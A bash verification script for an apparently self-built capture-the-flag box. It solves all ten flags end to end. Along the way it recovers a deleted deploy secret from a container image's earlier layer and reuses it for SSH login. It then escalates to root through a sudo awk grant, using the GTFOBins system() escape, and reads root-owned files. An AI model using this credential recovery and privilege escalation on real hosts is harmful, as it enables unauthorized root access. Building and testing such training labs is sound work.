#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, same
# as every other box in this series. Downloads and genuinely opens the
# layer tarball (via Python's tarfile module, run on the guest), rather
# than assuming its structure -- same "no shortcuts around the real
# puzzle" standard as every other check here.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2218
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"
DEPLOY_USER="ci-bot"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'cloudbreak-veteran-layers:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flag 1-2: plain web recon, including the download hint =="
F1=$(SSH "curl -s http://localhost:5000/docs" | grep -oE "${FLAG_PREFIX}"'\{[a-f0-9]{10}\}')
check 1 "$F1"
CHANGELOG=$(SSH "curl -s http://localhost:5000/changelog")
F2=$(echo "$CHANGELOG" | grep -oE "${FLAG_PREFIX}"'\{[a-f0-9]{10}\}')
check 2 "$F2"
echo "$CHANGELOG" | grep -q "/artifacts/nimbus-build-artifact.tar" || { echo "changelog doesn't hint at the download link" >&2; exit 1; }

echo "== Downloading the real layer tarball and genuinely opening it (Python tarfile, on the guest) =="
SSH "curl -s -o /tmp/nimbus-build-artifact.tar http://localhost:5000/artifacts/nimbus-build-artifact.tar"

INSPECT_PY=$(cat <<'PYEOF'
import sys, tarfile
tar = tarfile.open("/tmp/nimbus-build-artifact.tar", mode="r:")
names = tar.getnames()
required = [
    "layer-00/etc/nimbus/README.txt",
    "layer-01/etc/nimbus/deploy-secrets.env",
    "layer-02/etc/nimbus/build.conf",
    "layer-03/etc/nimbus/.wh.deploy-secrets.env",
    "layer-04/var/nimbus/build-info.txt",
]
missing = [r for r in required if r not in names]
if missing:
    print(f"MISSING: {missing}", file=sys.stderr)
    sys.exit(1)
whiteout = tar.getmember("layer-03/etc/nimbus/.wh.deploy-secrets.env")
if whiteout.size != 0:
    print(f"whiteout marker is not zero-length (size={whiteout.size})", file=sys.stderr)
    sys.exit(1)
print("---build-info---")
print(tar.extractfile("layer-04/var/nimbus/build-info.txt").read().decode(), end="")
print("---build-conf---")
print(tar.extractfile("layer-02/etc/nimbus/build.conf").read().decode(), end="")
print("---deploy-secrets---")
print(tar.extractfile("layer-01/etc/nimbus/deploy-secrets.env").read().decode(), end="")
PYEOF
)
SSH "cat > /tmp/inspect_tar.py" <<< "$INSPECT_PY"
INSPECT_OUT=$(SSH "python3 /tmp/inspect_tar.py")

BUILD_INFO=$(echo "$INSPECT_OUT" | sed -n '/---build-info---/,/---build-conf---/p' | sed '1d;$d')
F3=$(echo "$BUILD_INFO" | grep -oE "${FLAG_PREFIX}"'\{[a-f0-9]{10}\}')
echo "== Flag 3: the latest/top layer =="
check 3 "$F3"

BUILD_CONF=$(echo "$INSPECT_OUT" | sed -n '/---build-conf---/,/---deploy-secrets---/p' | sed '1d;$d')
F4=$(echo "$BUILD_CONF" | grep -oE "${FLAG_PREFIX}"'\{[a-f0-9]{10}\}')
echo "== Flag 4: a middle layer's build config, hinting at the secret's path =="
check 4 "$F4"
echo "$BUILD_CONF" | grep -q "/etc/nimbus/deploy-secrets.env" || { echo "build.conf doesn't hint at the secret's path" >&2; exit 1; }

DEPLOY_SECRETS=$(echo "$INSPECT_OUT" | sed -n '/---deploy-secrets---/,$p' | sed '1d')
F5=$(echo "$DEPLOY_SECRETS" | grep -oE "${FLAG_PREFIX}"'\{[a-f0-9]{10}\}')
echo "== Flag 5: the headline layer-archaeology recovery (also the SSH password) =="
check 5 "$F5"
echo "$DEPLOY_SECRETS" | grep -q "DEPLOY_API_KEY=${F5}" || { echo "deploy-secrets.env doesn't contain DEPLOY_API_KEY=<flag5>" >&2; exit 1; }
SSH_PASSWORD="$F5"

echo "== Flag 6: post-SSH-login confirmation, unreachable without the recovered credential =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F6=$(SSH "sshpass -p '$SSH_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ${DEPLOY_USER}@localhost 'cat /etc/nimbus-ci-welcome.txt'" | grep -oE "${FLAG_PREFIX}"'\{[a-f0-9]{10}\}')
check 6 "$F6"

echo "== Flag 7: SSH foothold's user.txt =="
F7=$(SSH "sshpass -p '$SSH_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ${DEPLOY_USER}@localhost 'cat user.txt'" | grep -oE "${FLAG_PREFIX}"'\{[a-f0-9]{10}\}')
check 7 "$F7"

SUDO_L=$(SSH "sshpass -p '$SSH_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ${DEPLOY_USER}@localhost 'sudo -l'")
echo "$SUDO_L" | grep -q "/usr/bin/awk" || { echo "sudo -l doesn't show the awk grant" >&2; exit 1; }

echo "== Flag 8-10: the 'awk' GTFOBins escape (BEGIN-only program, system() call), as ci-bot =="
# A BEGIN-only awk program never reads stdin (POSIX: a program
# consisting solely of BEGIN actions never reads input at all), so
# `sudo awk -f <file>` with a file containing only `BEGIN {
# system("...") }` runs the given shell command as root and exits
# immediately -- no marker trick needed, unlike e.g. the nmap NSE
# escape used elsewhere in this project. Written to a file over the
# OUTER ssh session's own stdin (rather than inlined as a shell
# argument) so the shell command's own quote characters never collide
# with the several levels of shell quoting this already nests through
# (local -> outer SSH -> inner sshpass/ssh as ci-bot).
escalate_via_awk() {
    local shell_command="$1" outfile="/tmp/x_$$.awk"
    SSH "cat > $outfile" <<< "BEGIN { system(\"${shell_command}\") }"
    SSH "sshpass -p '$SSH_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ${DEPLOY_USER}@localhost 'sudo awk -f $outfile'"
}
AUDIT_OUT=$(escalate_via_awk "cat /var/log/ci-pipeline-audit.log")
F8=$(echo "$AUDIT_OUT" | grep -oE "${FLAG_PREFIX}"'\{[a-f0-9]{10}\}')
check 8 "$F8"

ROOT_OUT=$(escalate_via_awk "cat /root/decommission_notes.txt /root/root.txt")
F9=$(echo "$ROOT_OUT" | grep -oE "${FLAG_PREFIX}"'\{[a-f0-9]{10}\}' | sed -n 1p)
check 9 "$F9"
F10=$(echo "$ROOT_OUT" | grep -oE "${FLAG_PREFIX}"'\{[a-f0-9]{10}\}' | sed -n 2p)
check 10 "$F10"

WHOAMI=$(escalate_via_awk "id -u")
[ "$(echo "$WHOAMI" | tr -d '[:space:]')" = "0" ] || { echo "GTFOBins escalation didn't actually reach uid 0 (got: $WHOAMI)" >&2; exit 1; }

echo
echo "All 10 flags verified end-to-end."
